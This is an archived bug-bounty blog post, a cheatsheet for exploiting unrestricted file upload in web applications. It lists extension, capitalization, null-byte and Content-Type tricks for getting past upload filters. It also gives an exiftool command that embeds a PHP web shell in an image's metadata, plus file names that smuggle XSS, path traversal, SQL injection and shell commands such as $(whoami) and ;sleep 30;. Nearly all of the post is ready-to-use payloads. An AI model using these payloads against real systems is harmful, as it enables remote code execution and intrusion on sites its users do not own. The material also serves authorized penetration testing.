# Unrestricted File Upload

- **Source URL:** https://s7-0x0.medium.com/unrestricted-file-upload-40af3814e943?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20230127045932/https://s7-0x0.medium.com/unrestricted-file-upload-40af3814e943
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/1512 (id 1512)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Cheatsheet for Unrestricted File Upload

# Bypass Filter:

## Name:

**1. Use Alternate extensions:**

- PHP: .php, .php2, .php3, .php4, .php5, .php6, .php7, .phps, .phps, .pht, .phtm, .phtml, .pgif, .shtml, .htaccess, .phar, .inc, .hphp, .ctp, .module, phps, phpt, phtml, phtm
- SP: .asp, .aspx, .config, .ashx, .asmx, .aspq, .axd, .cshtm, .cshtml, .rem, .soap, .vbhtm, .vbhtml, .asa, .cer, .shtml, .asa(IIS \<= 7.5), .aspx;1.jpg # (IIS \< 7.0)
- sp: .jsp, .jspx, .jsw, .jsv, .jspf, .wss, .do, .action
- Coldfusion: .cfm, .cfml, .cfc, .dbm
- Flash: .swf
- Perl: .pl, .cgi, .pm, .lib
- Erlang Yaws Web Server: .yaws
- Perl: .pl, .pm, .cgi, .lib
- Coldfusion: .cfm, .cfml, .cfc, .dbm

**2. Random capitalization:** PhP, pHp, …

**3. Adding special characters before or after the extension ( brute force with Burp ) :**

- %20
- %0a
- %00
- %0d
- /
- \
- .
- ….
- ….
- ;
- ./
- .\
- \x00
- file.php123png

**4. Break limit:** AA….AAA.php.png

## 5. Duplicate extension:

- file.php.png.jpg
- file.php%00.png

## Content-Type:

- Change from *Content-type: application/x-php* to *Content-type: image/jpeg*
- More: [https://github.com/danielmiessler/SecLists/blob/master/Miscellaneous/web/content-type.txt](https://github.com/danielmiessler/SecLists/blob/master/Miscellaneous/web/content-type.txt)

## Magic byte:

List of file signature: [https://en.wikipedia.org/wiki/List\_of\_file\_signatures](https://en.wikipedia.org/wiki/List_of_file_signatures)

## Exif:

exiftool -Comment=’\<?php system($\_REQUEST\[‘cmd’\]); ?>’ test.png

# Other exploit:

## XSS:

\<svg onload=alert(document.domain)>

## Path Traversal

../../../file.png

## SQLi

sleep(10) — -.jpg

## RCE

a\`whoami\`z.jpg

a$(whoami)x.jpg

a;sleep 30;z.jpg
